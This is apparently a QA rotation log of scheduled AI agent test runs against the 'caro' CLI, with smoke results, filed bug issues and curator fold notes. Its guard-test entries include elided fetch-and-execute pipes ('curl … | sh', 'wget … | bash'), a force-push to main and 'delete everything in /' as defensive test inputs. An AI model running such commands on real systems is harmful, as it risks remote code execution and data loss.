> Folded from #1780 into this state on 2026-11-22. The run read this state first and copied it to its branch `claude/peaceful-hopper-o95zhc`; the folded files differ from the state only by the 2026-11-22 rows. It filed one new issue, #1779 (P1). Static reading of main confirms it: `run_caroml_experiment` in `src/main.rs` sets `adopted_id` inside the step loop, so it holds only the last step's `_stepN` id, and `caro history` shows the shared generation id. No earlier issue names `adopt` or `experiment`.


**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C. Commit under test: `aa1b0e6` (main, 2026-11-02).
**Branch**: `claude/peaceful-hopper-o95zhc` (session-assigned). State read first with `git show origin/automation/routine-status:state/qa-rotation/<file>`, per CONTRACT.md §5.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: lists `guard`, `export`, `experiment`, `adopt`, `why`, all CaroML verbs
- `caro doctor` → **PASS**: advisory only (no model, no Ollama; expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher)

### Slot B — Recent diff

Skipped. `origin/main` is still `aa1b0e6` (2026-11-02), the same commit as the 2026-11-21 run. No PRs merged since.

### Slot C — CaroML `experiment / adopt / why` (matrix #22)

Workspace: a scratch dir with a 3-step `disk-report.caro`. Nothing executed; `run` only with `--dry-run`.
- `caro why` before a lock → **PASS**: `HardRegen`, reason "no lock file present", rc=0.
- `caro experiment` before a lock → **PASS**: clear error naming `caro generate`, rc=1.
- `caro generate --platform linux` then `why` → **PASS**: `UseCache`, "cache is fresh". Cosmetic: the decision prints in Debug quotes (`"UseCache"`). Not filed.
- `caro experiment --platform linux` → adds one inactive challenger per step, but prints only `gen_2026-11-22_linux_d_step2`.
- `caro adopt --variant gen_…_d_step2` → **FAIL**: promotes step 3 only; steps 1–2 keep `gen_…_a`. The id that `history` shows (`gen_…_d`) gives "not found". Filed **#1779** (P1). Same code: the suffix is `_d`, not `_b`, because it counts steps, not generations (noted in #1779).
- `adopt` error paths → **PASS**: unknown id and already-active id both give clear errors, rc=1.
- `history` → **PASS**: shows both generations with `trigger: experiment`.
- `run --dry-run` → **PASS** (mock `echo` steps; #1777 known).

### Findings

- [#1779](https://github.com/wildcard/caro/issues/1779) — `caro adopt` promotes only the last step of a multi-step `caro experiment` challenger (P1). `fp:qa-rotation/caroml-adopt-single-step`

### Followups

- **Prompt drift (3rd run):** the scheduled prompt still says main's `.claude/memory/qa-*.md` and a PR. This run read the status-branch state first, so it did not repeat #10.
- **Push target:** this session may push only to `claude/peaceful-hopper-o95zhc`. So this run did not run `bin/routine-status state put`. The updated state files are on that branch under `.claude/memory/`, for the owner to fold in.
- `gh` CLI: only `gh api search` used; MCP for issue filing.
- Next Slot C: #23 (CaroML `caro do` Carofile job runner).

---

## 2026-11-21 — Scheduled run (Slot A + Slot B + Slot C)

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. Commit under test: `aa1b0e6` (main, 2026-11-02).
**Branch**: `claude/peaceful-hopper-32aqql` (session-assigned). No PR: this state is written with `bin/routine-status state put`, per `.claude/automation/CONTRACT.md` §5.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: lists `guard`, `export`, `ai`, all CaroML verbs
- `caro doctor` → **PASS**: advisory only (no model at start, no ready backend; expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher). The qwen2.5-coder-1.5b model downloaded later in the run (FLAKE-001 not triggered).

### Slot B — Recent diff

No commits on main since 2026-11-02, the same commit as the 2026-11-20 run. Re-checked the newest PRs quickly:
- #1740 `config reset safety` → **PASS** (Strict → Moderate). Note: `CARO_CONFIG_DIR` is ignored; config went to `~/.config/caro` (BW-038, known).
- #1737 `caro test --backend mlx` → **PASS**: parse-time error, rc=2.
- #1710 `caro ai --once </dev/null` → **PASS**: message names trailing text and stdin, rc=1.
- #1685/#1687 `caro guard test` → **PASS**: `curl … | sh` and `wget -qO- … | bash` deny rc=2; `ls -la` none rc=0. The deny reason says "targets a catastrophic, irrecoverable location", which is #1772 (open). Not re-filed.

### Slot C — CaroML `run / generate / render / history` (matrix #21)

This run first read main's stale May copy and re-tested #10 (`caro ai --once`): same CPU-stub result as 2026-11-20 (#1269, #1760). Not re-filed. It then read this state and picked #21, the lowest testable "never" row (#19 is blocked by #1269, #20 needs Ollama).
- `caro new` / `check` → **PASS**. `check` accepts the scaffold's `<placeholder>` lines as `ok` (minor, not filed).
- `caro render` → **PASS**: Markdown with title, why, platform prefs and steps.
- `caro history` / `run --dry-run` before a lock → **PASS**: clear errors that name `caro generate`, rc=1.
- `caro generate disk-report --platform linux` → **FAIL**: prints `generated`, rc=0, but every step is `echo "<DO text>"` from `backend = "mock"`. `--backend embedded` fails: "only `mock` is supported until PR 5". `generate --help` says the default is the configured backend. Filed **#1777** (P1, release-gap).
- `caro run --dry-run` / `history` after generate → **PASS** (they show the mock plan and lineage correctly).
- `caro export -o ./out.sh` → **PASS**, but the header says "`caro upgrade` to refresh", and no such subcommand exists. Filed **#1778** (P3).
- Nothing was executed: only `--dry-run` and file output.

### Findings

- [#1777](https://github.com/wildcard/caro/issues/1777) — `caro generate` always uses the mock backend; help says configured backend (P1, release-gap). `fp:qa-rotation/caroml-generate-mock-only`
- [#1778](https://github.com/wildcard/caro/issues/1778) — runbook header names nonexistent `caro upgrade` (P3). `fp:qa-rotation/runbook-caro-upgrade-missing`

### Followups

- **Prompt drift (again):** the scheduled prompt still says to read `.claude/memory/qa-*.md` on main and open a PR. CONTRACT.md §5 and the 2026-11-20 fold note say state lives here. The prompt should say `bin/routine-status state get qa-rotation <file>` first. Until it does, each run starts from the May copy and repeats #10.
- `gh` CLI token is invalid; GitHub MCP and `gh api search` worked.
- Next Slot C: #22 (CaroML `experiment / adopt / why`).

---

## 2026-11-20 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1776 into this state on 2026-11-20. The run read main's May copy and used the branch `claude/peaceful-hopper-eped6h`. It filed one new issue, #1775 (P2). Static reading of main confirms it: `main()` reads stdin through `is_stdin_available()` and `read_stdin()` (around line 3578 of `src/main.rs`) before the `--show-config` handler (around line 3775), so `--show-config` blocks on an open pipe. #1754 only stops that read when a prompt is given, so it does not cover `--show-config`. No earlier issue names `--show-config`. Its `caro ai --once` failure is the CPU stub of #1269; #1760 is an open duplicate. The run asks where QA state should live: it lives on `automation/routine-status` under `state/qa-rotation`, and the PR is closed. The ids #1178, #1373, #1443, #1477 and #1496 it lists are older QA PRs that were also closed unmerged.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. Commit under test: `aa1b0e6` (main, 2026-11-02).
**Branch**: `claude/peaceful-hopper-eped6h` (session-assigned; the harness allows no other push target).

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: lists `guard`, `export`, `suggest`, `ai`, all CaroML verbs
- `caro doctor` → **PASS**: advisory only (no model yet, no ready backend; expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher). FLAKE-001 did not recur: the qwen2.5-coder-1.5b model downloaded later in the run.
- `caro --show-config` (advertised by doctor) → **FAIL**: blocks forever when stdin is an open pipe → filed #1775.

### Slot B — Recent diff

The last log entry on main is 2026-05-07, so "since last run" spans about 50 commits (shallow clone). Covered the 5 newest merged PRs only:
- #1740 `caro config reset <key>` → **PASS**: resets only `safety`; `log_level` stays. Unknown key → error, rc=1.
- #1737 `caro test --help` → **PASS**: lists only `static, embedded`.
- #1710 `caro ai` no-prompt error → **PASS**: no `-p` suggestion; rc=1.
- #1706 platform `ls --version` timeout → not exercised (needs a slow-`ls` fixture); build + doctor green.
- #1716 harness docs → no runtime surface.
- Also re-checked open #1723 (top-level stdin hang): reproduced (`sleep 20 | caro -p x --dry-run` → rc=124). Fix PR #1754 is open.

### Slot C — `caro ai --once` (matrix #10)

- `--help` text is accurate (`--once` is "the only mode supported today").
- 4 prompts (`list files…`, `show disk usage`, `find all txt files…`, `delete everything in root`), with and without `--new-session` → **FAIL**: every one returns `Error: backend error: Clarification needed: What exactly should be deleted?`, rc=1.
- Cause: `src/backends/embedded/cpu.rs:62-70` is a keyword placeholder, not real inference. The full system prompt contains `rm`, so every request hits the "delete" branch. The top-level path hides this because the static matcher answers first.
- Already tracked: #1760 (open, filed against `aa1b0e6`). Not re-filed. History: #1500, #1523, #1735 closed but the bug came back each time.
- `caro ai` with an open stdin pipe and `-p` → rc=2 (clap rejects `-p`, as #1710 intends).

### Findings

- [#1775](https://github.com/wildcard/caro/issues/1775) — `cli: caro --show-config blocks forever on an open stdin pipe (not covered by #1754)` (P2)
- Reproduced, not re-filed: #1760 (ai --once stub answer, P1-class), #1723 (top-level stdin hang, P1).

### Followups

- QA memory PRs #1178, #1373, #1443, #1477, #1496 were all closed unmerged. Memory on main stayed at 2026-05-07, so each run restarts the same rotation. The owner should merge or say how to store QA state (for example `bin/routine-status state put`).
- The `embedded-cpu` backend is a placeholder on every non-Apple-Silicon build. Issues against it close and reopen in a cycle (#1500 → #1523 → #1735 → #1760). This needs an owner decision, not another bug report.
- No `.claude/memory/qa_agent_role.md` on main; prompt is the only contract.
- Next Slot C candidate: #11 `caro ai --continue-session` (also never). Expect the same #1760 failure; consider #13 `caro suggest` instead.

---

## 2026-11-19 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1774 into this state on 2026-11-19. The run read main's May copy and used the branch `claude/peaceful-hopper-ldn1zd`. It filed no issue. Its `caro ai --once` failure is the CPU stub of #1269; #1760 is an open duplicate. #1772 and #1720 are open and already in this state. Its Slot B checks are help, exit-code and error-message checks, so no other surface changes. It names #1755 as an open QA PR: that PR was missed on its day and is folded into this state on the same day as this one.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C.

### Slot A — Smoke

- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**: all subcommands listed, including `guard`, `export`, `suggest`
- `caro doctor` → **PASS**: advisory only (no model, no Ollama — expected in sandbox)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher, [duration omitted])

### Slot B — Recent diff

Last log entry on `main` is 2026-05-07; 199 PRs merged since. Covered the 20 most recent (2026-10-19 → 2026-11-02):

- #1740 `caro config reset <key>` → PASS (reset `safety` Strict → Moderate; unknown key exits 1 with valid-key list)
- #1737 `caro test --help` → PASS (lists only `static, embedded`)
- #1710 `caro ai` no-prompt error → PASS (suggests `caro ai --once "..."`, no `-p`; exit 1)
- #1683 `caro guard test` → PASS (`curl … | sh` deny, exit 2; `ls -la` exit 0). `guard setup --verify` without target prints usage.
- #1685 `caro guard audit verify/tail` → PASS (empty log message; tail shows shadow-mode record)
- #1687 fetch-and-execute pattern → PASS (`curl … | sh` matched). Label text still says "catastrophic location" — already #1772.
- `git push --force origin main` rated safe by guard — already #1720.
- Docs/CI/security-only PRs (#1716, #1731, #1700, #1689, #1691, #1696, #1669, #1680) — no CLI surface to smoke.

### Slot C — `caro ai --once` scripted conversational mode (#10)

- `caro ai --once "<prompt>"` for 4 different prompts (list files, find python files, disk usage, delete .tmp) → **FAIL**: every prompt returns `Error: backend error: Clarification needed: What exactly should be deleted?`
- Same with `--new-session` and with prompt on stdin. Exit code 1.
- Duplicate of open [#1760](https://github.com/wildcard/caro/issues/1760) (P1, regression) — still reproduces on `aa1b0e6`. No new issue filed.

### Findings

- None new this pass. Re-confirmed #1760 on `aa1b0e6`.

### Followups

- FLAKE-001 (model download) not seen: dry-run now resolves via static matcher without download.
- Memory files on `main` are still at the 2026-05-07 bootstrap (#1603). Open QA PR #1755 (2026-11-08) is unmerged; this PR may conflict with it.
- Slot B backlog: ~179 PRs between 2026-05-07 and 2026-10-19 were not smoke-tested.
- No `.claude/memory/qa_agent_role.md` on `main` yet; no drift to report.
- Next Slot C candidate: #11 `caro ai --continue-session` (never tested; likely blocked by #1760).

---

## 2026-11-18 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1773 into this state on 2026-11-18. This run read this state, not main's May copy, and used the branch `claude/peaceful-hopper-733wo2`. It filed two new issues. #1771 is confirmed in main's code by static reading: `CliApp::with_overrides` in `src/cli/mod.rs` carries the config-file approval mode into the runtime config but not the safety level, `CliConfig::default()` sets Moderate, and `--safety` falls back with `unwrap_or(self.config.safety_level)`. #1772 is confirmed in main: the note "Critical: command targets a catastrophic, irrecoverable location" is at `src/safety/mod.rs`. No earlier issue covers either. The run asks for no merge; the PR is closed.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. State read from `automation/routine-status:state/qa-rotation/` (main's copy is the stale May bootstrap, #1603). Slot C picked from that state, not from main's matrix.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS**
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory: no ready backend, expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la` (static matcher)

### Slot B — Recent diff
No new merges since the 2026-11-17 run (main head still aa1b0e6). Spot-checked the newest five merges:
- #1740 `config reset <key>`: PASS (per-key reset, unknown key exits 1).
- #1737 `test --help`: PASS (lists static, embedded).
- #1710 `caro ai` no-prompt error: PASS (no `-p` hint).
- #1685 `caro guard audit`: PASS (help and subcommands present).
- #1687 fetch-and-execute patterns: verdict PASS (`curl | sh` → deny, `guard test` exit 2). The reason text is wrong → #1772.

### Slot C — `caro --safety strict/moderate/permissive` modes (#29)
Picked #29: oldest "never" rows #19 and #20 need a model or Ollama, which the sandbox lacks.
- Valid `--safety permissive` reaches the run (`--verbose` shows `Safety: Permissive`). PASS.
- `caro config set safety strict` then a run with no flag → `--verbose` shows `Safety: Moderate`. FAIL → #1771.
- `--safety strct` / `--safety bogus` → exit 0, silent Moderate. FAIL → #1771.
- End-to-end block/confirm differences could not be shown: static matcher has no Medium/High output for the prompts tried, and the embedded CPU stub answers "What exactly should be deleted?" (#1269).

### Findings
- [#1771](https://github.com/wildcard/caro/issues/1771) — safety: `config set safety strict` ignored; `--safety <typo>` silently Moderate (P1)
- [#1772](https://github.com/wildcard/caro/issues/1772) — safety: `curl | sh` labelled "targets a catastrophic, irrecoverable location" (P3)

### Followups
- Not filed (already tracked): `delete old log files older than 7 days` → `find . -type f -mtime -7` (wrong direction, no delete; #1628 family). `kill the process on port 3000` → literal `kill PID` (#1767 family).
- `--output json` still shows `executed: true` with `dry_run: true`; that is documented behaviour since #1217 (`src/cli/mod.rs:79`), so not a bug.
- Prompt drift: the stored prompt still says to read main's memory and open a PR; the state contract (`.claude/automation/CONTRACT.md` §5, #1603) says use `bin/routine-status state`. This run followed the prompt and opened a PR on the session branch `claude/peaceful-hopper-733wo2`.
- FLAKE-001 not observed (dry-run used the static matcher).

---

## 2026-11-17 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1770 into this state on 2026-11-17. The run read main's May copy. It filed no issue. Its `caro ai --once` failure is the CPU stub of #1269; #1760 and #1763 are open duplicates. Its Slot B checks (#1740, #1737, #1710) are help and error-message checks, so no other surface changes. The run asks to merge its PR; the state lives on `automation/routine-status`, so the PR is closed instead. The 2026-11-16 run opened no PR.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B + C. Note: `gh` token invalid in sandbox; GitHub MCP tools used instead.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory: no ready backend, expected)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`

### Slot B — Recent diff
Last merged PRs: #1740 (`config reset KEY`), #1737 (`test --help` backends), #1710 (`caro ai` no-prompt error). Smoke-tested all three: `config reset [KEY]` help OK; `test --backend` lists static, embedded; `ai --once` no-prompt error no longer suggests `-p`. All PASS.

### Slot C — `caro ai --once` (#10)
- No prompt → clear error, PASS.
- `ai --once --new-session "list files"` and `"show disk usage"` → **FAIL**: `Clarification needed: What exactly should be deleted?` (3/3). Already filed as #1760; #1763 is the same cause in `assess`.
- Root cause: `src/backends/embedded/cpu.rs:62` stub matches `prompt.contains("rm")`/`"delete"` against the full system prompt, so it always hits the delete branch.

### Findings
None new this pass; duplicates of #1760 / #1763 not re-filed.

### Followups
- Memory files on main are stuck at the 2026-05-07 bootstrap (#1603); earlier rotation PRs were closed unmerged. Merge this PR to unstick.
- FLAKE-001 (model download) not observed this pass: dry-run used the static matcher.

---

## 2026-11-15 — Scheduled run (Slot A + Slot C)

> Folded from #1768 into this state on 2026-11-15. The run read main's May copy and used the branch `claude/peaceful-hopper-mbhgu8`. It filed no issue. Its `caro ai --once` failure is the CPU stub of #1269; #1760 and #1763 are open duplicates of it. The run asks to merge its PR to keep main's dates usable; the state lives on `automation/routine-status`, so the PR is closed instead.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last log entry on main is 2026-05-07, earlier rotation PRs were closed unmerged, so no usable last-run date).

### Slot A — Smoke
- Build `--features embedded-cpu`: PASS ([duration omitted])
- `--version`: PASS (`caro 1.5.0 (aa1b0e6 2026-11-02)`)
- `--help`: PASS
- `doctor`: PASS (advisory: embedded needs model download, Ollama not installed)
- `-p 'list files in current directory' --dry-run`: PASS (`ls -la`)

### Slot C — Website + `caro ai --once`
- caro.sh `/`, `/docs/`, `/evals/`, `/es/`, `/fr/`, `/ja/`: all HTTP 200 with localized titles. JSON-LD `softwareVersion` is 1.5.0.
- `caro ai --once "list files"`: FAIL. Returns `backend error: Clarification needed: What exactly should be deleted?`. Same as open #1760 (and #1763 for `assess`). Not refiled.

### Findings
None new this pass. #1760 and #1763 still reproduce on 1.5.0.

### Followups
- `GH_TOKEN` is invalid for `gh`; GitHub MCP tools were used.
- Memory on main is stale because rotation PRs were closed unmerged. Merge this PR to keep Slot B dates usable.

---


## 2026-11-14 — Scheduled run (Slot A + Slot C)

> Folded from #1766 into this state on 2026-11-14. The run read main's May copy and used the branch `claude/peaceful-hopper-r8nypg`, not a `claude/qa-rotation-` branch. It filed no issue. Its Slot C result matches surface 14's note: the duplicated text in the invalid-safety-value error is already recorded there.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last log entry on main is 2026-05-07; six months of merges, no representative sample).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` -> PASS ([duration omitted])
- `caro --version` -> PASS: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` -> PASS
- `caro doctor` -> PASS (no model downloaded, expected)
- `caro -p 'list files in current directory' --dry-run` -> PASS: `ls -la`, no model download needed

### Slot B — Recent diff
Skipped. Recent merged PRs are QA rotation PRs only (#1749-#1765) plus #1740 (`config reset`, covered by Slot C).

### Slot C — `caro config get/set/show/reset` (#14)
- `show`, `get`, `set safety strict`, `reset safety`, full `reset` -> PASS (isolated HOME)
- Unknown key -> exit 1 with valid-key list; invalid safety value -> exit 1 -> PASS
- Cosmetic: invalid-value error repeats itself ("Invalid safety level 'bogus': Invalid safety level 'bogus'. ...") (P3, not filed)

### Findings
None this pass.

### Followups
- `gh` auth failed (GH_TOKEN invalid); GitHub MCP tools used instead. Owner should rotate the token.
- Work done on branch `claude/peaceful-hopper-r8nypg` (session-designated), not `claude/qa-rotation-2026-11-14`.
- Earlier rotation PRs (#1749-#1765) exist but main's log has only the bootstrap entry; they may be unmerged.

---

## 2026-11-13 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1765 into this state on 2026-11-13. The run read main's May copy and fired late (15:18 UTC). It filed no issue. Its Slot B checks (#1740, #1737, #1710; all merged 2026-11-02) are help and error-message checks, so surface 14 keeps its 2026-11-12 result. The clarification JSON it saw for an ambiguous risky prompt has the same shape as the CPU stub reply of #1269; the run did not name the backend.

**Trigger**: scheduled cron 14:00 UTC (fired 15:18 UTC).
**Rotation**: A + B + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS**: advisory only, no model cached
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`, dry-run, [duration omitted] (static matcher)

### Slot B — Recent diff
Many PRs since 2026-05-07. Sampled the newest surfaces:
- #1740 `caro config reset [KEY]` → PASS (help text and key list correct). Did not exercise a real reset against a set key (`safety.level` is not a valid key; valid key is `safety`).
- #1737 `caro test --help` backend list → PASS (`static, embedded`).
- #1710 `caro ai` no-prompt error → PASS (no longer suggests `-p`).

### Slot C — `--output json` / `--output yaml` (#15, #16)
- JSON parses with `json.load`; keys: generated_command, explanation, executed, dry_run, blocked_reason, requires_confirmation, ...
- YAML output well-formed, same fields.
- Ambiguous risky prompt returns clarification JSON (`needs_clarification`, `question`) rather than a command; shape differs from the normal result, so consumers must handle both.

### Findings
None this pass

### Followups
- Model download not retried this pass (static backend served the prompt), so the cold-start flake was not observed.
- Coverage matrix is stale for most rows (last tested 2026-05-07, binary was 1.3.0).

---

## 2026-11-12 — Scheduled run (Slot A + Slot C)

> Folded from #1764 into this state on 2026-11-12. The run read main's May copy. Its #1763 (`caro assess` prints the deletion clarification) is the CPU stub of #1269, not a working `assess`: the `Assess` subcommand is commented out in `src/main.rs` (disabled since v1.1.0-beta.1), so `caro assess` is read as a prompt and reaches the stub. It is recorded as another duplicate of #1269, and surface 12 stays excluded. Its `suggest` check was a usage error only, so surface 13 keeps its 2026-09-27 result.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last logged run on main is 2026-05-07; prior rotation PRs were closed unmerged).

### Slot A — Smoke
- build: PASS; `--version`: PASS (1.5.0, aa1b0e6); `--help`: PASS; `doctor`: PASS; dry-run `list files in current directory`: PASS (`ls -la`)

### Slot C — assess / suggest / test (#12, #13, #18)
- `caro test --backend static`: PASS (11/11)
- `caro suggest list files`: usage error (query must be one quoted arg); expected clap behavior
- `caro assess`: FAIL — prints "What exactly should be deleted?" (same symptom as #1760)
- `caro ai --once "show disk usage"`: still FAIL (#1760 open)

### Findings
- [#1763](https://github.com/wildcard/caro/issues/1763) — cli: `caro assess` prints deletion clarification (P1)

### Followups
- `gh` token invalid; GitHub MCP tools used.
- Fix for #1760 should also cover #1763.

---

## 2026-11-11 — Scheduled run (Slot A + Slot C)

> Folded from #1762 into this state on 2026-11-11. The run read main's May copy. Its "FLAKE-002" collides with the existing FLAKE-002 (`caro ai --once`), so the stdin hang is recorded here as FLAKE-004; it matches the open #1723 (the top-level path reads stdin whenever it is not a terminal, even with `-p`; checked in `src/main.rs`). Its PASS for surface 17 covers the valid shells only: #1750 (an unknown shell) is still open.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last logged run was 2026-05-07, ~6 months of merges, too broad for one pass).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory; no model downloaded)
- `caro -p 'list files in current directory' --dry-run` → **PASS** (static backend, dry-run OK)

### Slot C — Output formats / completion / config (#14-#17)
- `-o json` → **PASS**: valid JSON with `generated_command`
- `-o yaml` → **PASS**: well-formed
- `caro completion bash|zsh|fish` → **PASS**: 566/424/89 lines; bash output passes `bash -n`
- `caro config show` → **PASS**

### Findings
None this pass

### Followups
- `GH_TOKEN` in the routine environment is invalid (`gh` fails); GitHub MCP tools work. Rotate the token.
- Once, `caro -p 'list files' --dry-run -o json | python3 ...` hung >[duration omitted] with inherited stdin; rerun with `</dev/null` finished instantly. Not reproduced; possible stdin read in non-tty mode. Watch (FLAKE-002).
- Slot B backlog: ~6 months of merged PRs not swept.

---


## 2026-11-10 — Scheduled run (Slot A + Slot B + Slot C)

> Folded from #1761 into this state on 2026-11-10. The run read main's May copy, so it could not see that #1269 is the open canonical issue for the CPU stub: its #1760 is recorded here as another duplicate of #1269, and "5th recurrence" and "regression" are not supported (the stub has been there since #1269, filed 2026-06-26). Its one-time hang under the run's time limit is recorded as the cold-start case of FLAKE-002 (#1408).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + B (light) + C.

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → **PASS** ([duration omitted])
- `caro --version` → **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` → **PASS**
- `caro doctor` → **PASS** (advisory)
- `caro -p 'list files in current directory' --dry-run` → **PASS**: `ls -la`
- Note: `gh` token (GH_TOKEN) invalid in this sandbox; used GitHub MCP tools for filing/PR.

### Slot B — Recent diff
Memory on main is stale (last entry 2026-05-07; prior QA PRs unmerged), so only the newest merged PRs were sampled: #1740 (`caro config reset KEY`) → `config reset --help` shows `[KEY]`, PASS; #1710 (`caro ai` no-prompt error) → error now says `caro ai --once "list files"`, PASS.

### Slot C — `caro ai --once` (#10)
Reproduced 3/3: every prompt returns `Clarification needed: What exactly should be deleted?`. Cause: stub in `src/backends/embedded/cpu.rs:62` matches "rm" in the system prompt.

### Findings
- [#1760](https://github.com/wildcard/caro/issues/1760) — `ai: caro ai --once still answers "What exactly should be deleted?"` (P1, regression; 5th recurrence after #1494/#1500/#1523/#1673/#1735)

### Followups
- `caro ai --once` hung >[duration omitted] once under `timeout 60` with no output (first run, model load); not reproduced afterwards. Watch as possible flake.
- Model `qwen2.5-coder-1.5b` was present this time; FLAKE-001 not observed.

---

## 2026-11-09 — Scheduled run (Slot A + Slot C)

> Folded from #1756 into this state on 2026-11-09. The run read main's May copy. The rotation PRs it calls closed unmerged (#1743 to #1751) were folded into this state, and #1750 is tracked here. Its Slot C line reads the reply "What exactly should be deleted?" to `--safety strict -p 'delete everything in /'` as a safety clarification. It is not: it is the CPU stub of #1269, which answers that way for any prompt containing "delete" or "rm" (`src/backends/embedded/cpu.rs`).

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (B: no PRs merged; main still at aa1b0e6, 2026-11-02).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` → PASS ([duration omitted])
- `caro --version` → PASS (`caro 1.5.0 (aa1b0e6 2026-11-02)`)
- `caro --help` → PASS
- `caro doctor` → PASS (no model cached, advisory only)
- `caro -p 'list files in current directory' --dry-run` → PASS (`ls -la`); FLAKE-001 did not recur

### Slot B — Recent diff
No PRs merged since the last run.

### Slot C — `caro config` + `--output json/yaml`
- `config set safety strict`, `get`, `reset` → PASS; invalid value exits with a clear error listing valid values
- `--output json` stdout parses as valid JSON; `--output yaml` renders correctly → PASS
- `--safety strict -p 'delete everything in /' --dry-run` → asks "What exactly should be deleted?" (clarification, no command emitted)

### Findings
None this pass.

### Followups
- Earlier rotation PRs (#1743, #1744, #1746, #1749, #1751) were closed unmerged, so memory on main still ends at 2026-05-07. #1750 (`caro completion <unknown-shell>` exits 0) was filed 2026-11-05 and is not tracked on main yet.
- `gh auth` token is invalid in the sandbox; GitHub MCP tools work.

---

## 2026-11-08 — Scheduled run (Slot A + Slot C)

> Folded from #1755 into this state on 2026-11-19, late: the run used the branch `claude/peaceful-hopper-5e0vc9`, so the daily check on `claude/qa-rotation-` branches did not see it. The run read main's May copy. It filed no issue. Surface 14 keeps its later result.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (Slot B skipped: last log entry is 2026-05-07, ~6 months of merges; not triaged this pass).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` -> **PASS** ([duration omitted])
- `caro --version` -> **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` -> **PASS**
- `caro doctor` -> **PASS** (no model downloaded, advisory only)
- `caro -p 'list files in current directory' --dry-run` -> **PASS**: `ls -la`, no model download needed this time (FLAKE-001 not observed)

### Slot C — `caro config get/set/show/reset` (#14)
Run with a fresh temp HOME. set/get/show/reset (single key and full) all behave. Invalid value `safety=bogus` exits 1 with valid values listed. Unknown key lists valid keys. Note: `set safety.level` is rejected; valid key is `safety`. Not a defect.

### Findings
None this pass.

### Followups
- `gh` token invalid (GH_TOKEN); used GitHub MCP tools instead.
- Memory files date from 2026-05-07; Slot B backlog (May-Nov merges) not covered.
- Issue #1044 (CLAUDE.md version) not re-checked.
- Branch used: `claude/peaceful-hopper-5e0vc9` (session-designated) instead of `claude/qa-rotation-2026-11-08`.

---

## 2026-11-05 — Scheduled run (Slot A + Slot C)

> Folded from #1751 into this state on 2026-11-05. The run read main's May copy. The rotation PRs it calls closed unmerged (#1743, #1744, #1746, #1749) were folded into this state. Its new finding #1750 is confirmed in code: the `Completion` arm in `src/main.rs` calls `ShellType::from_str(&shell).unwrap_or(caro::ShellType::Bash)` and then exits 0.

**Trigger**: scheduled cron 14:00 UTC.
**Rotation**: A + C (B skipped: main still at aa1b0e6, no PRs merged since 2026-11-02 runs).

### Slot A — Smoke
- `cargo build --release --features embedded-cpu` -> **PASS** ([duration omitted])
- `caro --version` -> **PASS**: `caro 1.5.0 (aa1b0e6 2026-11-02)`
- `caro --help` -> **PASS**
- `caro doctor` -> **PASS**
- `caro -p 'list files in current directory' --dry-run` -> **PASS**: `ls -la`; FLAKE-001 did not recur

### Slot B — Recent diff
Skipped. No PRs merged since the last runs.

### Slot C — `caro completion bash/zsh/fish`
